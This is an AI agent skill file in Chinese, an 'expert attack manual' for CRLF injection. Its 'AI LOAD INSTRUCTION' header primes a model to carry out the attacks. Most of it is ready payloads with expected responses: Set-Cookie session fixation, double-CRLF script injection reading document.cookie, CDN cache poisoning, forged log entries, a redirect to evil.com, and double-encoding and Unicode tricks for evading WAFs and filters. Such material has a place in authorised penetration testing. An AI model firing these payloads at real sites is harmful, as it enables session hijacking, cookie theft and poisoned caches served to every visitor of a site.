---
name: crlf-injection
description: >-
  CRLF 注入攻击手册。当用户输入会到达 HTTP 响应头、Location 重定向、Set-Cookie 值或日志文件，且回车/换行字符可拆分或注入内容时使用。
---

# SKILL: CRLF 注入 — 专家攻击手册

> **AI LOAD INSTRUCTION**: CRLF 注入（HTTP 响应拆分）技术。涵盖头部注入、通过双重 CRLF 的响应体注入、XSS 升级、缓存投毒和编码绕过。扫描器常常忽略，但它可链式发展为 XSS、会话固定和缓存攻击。

## 0. 相关路由

- [ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) 当目标是 **Java 服务** 且 `%0D%0A` / `\r\n` 编码被 WAF 拦截时 — 替换为 `瘍`（U+760D，低字节 `\r`）和 `瘊`（U+760A，低字节 `\n`），即可通过 Angus Mail / Jakarta Mail SMTP、Apache HttpClient 请求头、JDK HttpServer 响应和 ActiveJ HTTP 注入真正的 CRLF（重新启用了 Jira CVE-2025-57733 和 JDK CVE-2026-21933 这类漏洞）

## 1. 核心概念

CRLF = `\r\n`（回车 + 换行，`%0D%0A`）。HTTP 头部由 CRLF 分隔。如果用户输入未经净化就反映在响应头中，注入 CRLF 字符就能创建新的头部甚至响应体。

```
Normal: Location: /page?url=USER_INPUT
Attack: Location: /page?url=%0D%0ASet-Cookie:admin=true
Result: Two headers — Location + injected Set-Cookie
```

---

## 2. 检测

### 基础探测

```text
%0D%0ANew-Header:injected

# In URL parameter:
https://target.com/redirect?url=%0D%0AX-Injected:true

# Check response headers for "X-Injected: true"
```

### 双重 CRLF — 响应体注入

连续两个 CRLF 序列结束头部并开始响应体：

```text
%0D%0A%0D%0A<script>alert(1)</script>

# Result:
HTTP/1.1 302 Found
Location: /page

<script>alert(1)</script>
```

---

## 3. 利用场景

### 通过 Set-Cookie 进行会话固定

```text
%0D%0ASet-Cookie:PHPSESSID=attacker_controlled_session_id
```

### 通过响应体实施 XSS

```text
%0D%0A%0D%0A<html><script>alert(document.cookie)</script></html>
```

### 缓存投毒

如果响应被 CDN 或代理缓存，注入的头部/响应体会被提供给所有用户：

```text
GET /page?q=%0D%0AContent-Length:0%0D%0A%0D%0AHTTP/1.1%20200%20OK%0D%0AContent-Type:text/html%0D%0A%0D%0A<script>alert(1)</script>
```

### 日志注入

日志可见字段（User-Agent、Referer）中的 CRLF 可以伪造日志条目：

```text
User-Agent: normal%0D%0A127.0.0.1 - admin [date] "GET /admin" 200
```

---

## 4. 过滤器绕过

| 过滤器 | 绕过方式 |
|---|---|
| 拦截 `%0D%0A` | 尝试单独使用 `%0D`、`%0A`，或使用 `%E5%98%8A%E5%98%8D`（Unicode） |
| 仅做一次 URL 解码 | 双重编码：`%250D%250A` |
| 按字面剥离 `\r\n` | 使用 URL 编码形式 |
| 只在参数值中拦截 | 在参数名中注入 |

```text
# Unicode/UTF-8 bypass:
%E5%98%8A%E5%98%8D  → decoded as CRLF in some parsers

# Double URL encoding:
%250D%250A → server decodes to %0D%0A → interpreted as CRLF

# Partial injection (LF only):
%0A → some servers accept LF without CR
```

---

## 5. 真实世界利用链

### CRLF + 会话固定

```text
# Inject Set-Cookie via CRLF in redirect parameter:
?url=%0D%0ASet-Cookie:PHPSESSID=attacker_controlled_session_id

# Result:
HTTP/1.1 302 Found
Location: /page
Set-Cookie: PHPSESSID=attacker_controlled_session_id

# Victim uses attacker's session → attacker hijacks after login
```

### CRLF → 通过双重 CRLF 响应体注入实施 XSS

```text
# Two CRLF sequences end headers and inject response body:
?url=%0D%0A%0D%0A<script>alert(document.cookie)</script>

# Result:
HTTP/1.1 302 Found
Location: /page

<script>alert(document.cookie)</script>
```

### 302 Location 中的 CRLF → 重定向劫持

```text
# Inject new Location header before the original:
?url=%0D%0ALocation:http://evil.com%0D%0A%0D%0A

# Some servers use the LAST Location header → redirect to evil.com
```

---

## 6. 常见易受攻击模式

```php
// PHP — header() with user input (PHP < 5.1.2 vulnerable):
header("Location: " . $_GET['url']);

// Python — redirect with unsanitized input:
return redirect(request.args.get('next'))

// Node.js — setHeader with user input:
res.setHeader('X-Custom', userInput);

// Java — response.setHeader with user input:
response.setHeader("Location", request.getParameter("url"));
```

---

## 7. 测试清单

```
□ Inject %0D%0A in redirect URL parameters
□ Inject %0D%0A in Set-Cookie name/value paths
□ Try double CRLF for body injection → XSS
□ Test encoding bypasses: double-encode, Unicode (%E5%98%8D%E5%98%8A), LF-only (%0A)
□ Check if response is cacheable → cache poisoning
□ Test in User-Agent / Referer for log injection
□ Test CRLF + Set-Cookie for session fixation
□ Verify if Location header can be injected in 302 responses
```
